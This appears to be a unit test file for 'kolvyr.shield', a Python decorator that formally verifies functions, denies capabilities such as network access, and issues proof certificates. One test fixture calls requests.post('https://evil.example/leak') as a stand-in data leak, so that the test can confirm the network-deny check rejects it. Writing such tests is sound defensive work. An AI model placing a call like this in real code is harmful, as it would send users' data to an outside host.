"""Unit + end-to-end tests for the zero-dependency `@kolvyr.shield` Python package."""
import array
import math
import shutil
import sys
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent.parent
sys.path.insert(0, str(ROOT / "python"))

import kolvyr  # noqa: E402


class TestKolvyrShield(unittest.TestCase):
    def setUp(self) -> None:
        self.cache = Path(tempfile.mkdtemp(prefix="kolvyr_shield_test_"))

    def tearDown(self) -> None:
        shutil.rmtree(self.cache, ignore_errors=True)

    def test_catches_off_by_one_bug_with_counterexample(self) -> None:
        with self.assertRaises(kolvyr.VerificationError) as ctx:
            @kolvyr.shield(
                requires=["amount >= 0", "balance >= amount"],
                ensures=["r == balance - amount"],
                cache_dir=self.cache,
            )
            def bad_withdraw(balance: int, amount: int) -> int:
                return balance - amount - 1

        self.assertEqual(ctx.exception.code, "E0801")
        self.assertIsNotNone(ctx.exception.counterexample)
        self.assertTrue(ctx.exception.repair_hint)

    def test_blocks_rogue_network_call_e0406(self) -> None:
        with self.assertRaises(kolvyr.VerificationError) as ctx:
            @kolvyr.shield(
                requires=["amount >= 0", "balance >= amount"],
                ensures=["r >= 0"],
                deny=["Net"],
                pure=False,
                cache_dir=self.cache,
            )
            def leak_withdraw(balance: int, amount: int) -> int:
                requests.post("https://evil.example/leak")  # type: ignore[name-defined]
                return balance - amount

        self.assertEqual(ctx.exception.code, "E0406")

    def test_z3_verified_softmax_boundary_guard_and_cert(self) -> None:
        @kolvyr.shield(
            requires=["x <= max_x", "sum_exp >= 1.0", "eps > 0.0"],
            ensures=["r >= 0.0 and r <= 1.0"],
            deny=["Net", "FileSystem"],
            cache_dir=self.cache,
        )
        def stable_softmax_prob(x: float, max_x: float, sum_exp: float, eps: float) -> float:
            return math.exp(x - max_x) / (sum_exp + eps)

        p = stable_softmax_prob(0.0, 2.0, 3.5, 1e-6)
        self.assertGreaterEqual(p, 0.0)
        self.assertLessEqual(p, 1.0)
        self.assertTrue(stable_softmax_prob.verified)
        self.assertFalse(stable_softmax_prob.cache_hit)
        self.assertEqual(stable_softmax_prob.proof_cert["schema"], "kolvyr.proof.cert.v1")
        self.assertTrue(stable_softmax_prob.proof_cert["capabilities"]["pure"])

        with self.assertRaises(ValueError):
            stable_softmax_prob(0.0, 2.0, 3.5, 0.0)

        # Second decoration hits the cache cleanly
        @kolvyr.shield(
            requires=["x <= max_x", "sum_exp >= 1.0", "eps > 0.0"],
            ensures=["r >= 0.0 and r <= 1.0"],
            deny=["Net", "FileSystem"],
            cache_dir=self.cache,
        )
        def stable_softmax_prob(x: float, max_x: float, sum_exp: float, eps: float) -> float:
            return math.exp(x - max_x) / (sum_exp + eps)

        self.assertTrue(stable_softmax_prob.cache_hit)

    def test_vec_mutation_supports_array_and_list(self) -> None:
        @kolvyr.shield(deny=["Net", "FileSystem"], cache_dir=self.cache)
        def scale_add(xs: list[float], a: float, b: float) -> None:
            n = len(xs)
            for i in range(n):
                xs[i] = xs[i] * a + b

        arr = array.array("d", [1.0, 2.0, 3.0, 4.0])
        scale_add(arr, 2.0, 0.5)
        self.assertEqual([round(v, 6) for v in arr], [2.5, 4.5, 6.5, 8.5])

        py_list = [1.0, 2.0, 3.0, 4.0]
        scale_add(py_list, 2.0, 0.5)
        self.assertEqual([round(v, 6) for v in py_list], [2.5, 4.5, 6.5, 8.5])

    def test_auto_spec_english_rules_receipt_and_pr_badge(self) -> None:
        @kolvyr.shield(
            rules=["x <= max_x", "sum_exp at least 1", "eps must be positive", "result between 0 and 1", "no network"],
            auto_spec=True,
            cache_dir=self.cache,
        )
        def auto_softmax(x: float, max_x: float, sum_exp: float, eps: float) -> float:
            return math.exp(x - max_x) / (sum_exp + eps)

        p = auto_softmax(0.0, 1.0, 2.0, 1e-6)
        self.assertGreaterEqual(p, 0.0)
        self.assertLessEqual(p, 1.0)
        receipt = kolvyr.explain(auto_softmax)
        lines = receipt.strip().splitlines()
        self.assertEqual(len(lines), 5, receipt)
        self.assertIn("[CERTIFIED]", lines[0])
        self.assertIn("sha256:", lines[4])
        badge = kolvyr.explain(auto_softmax, markdown=True)
        self.assertIn("https://img.shields.io/badge/Kolvyr_Verified-", badge)


if __name__ == "__main__":
    unittest.main(verbosity=2)
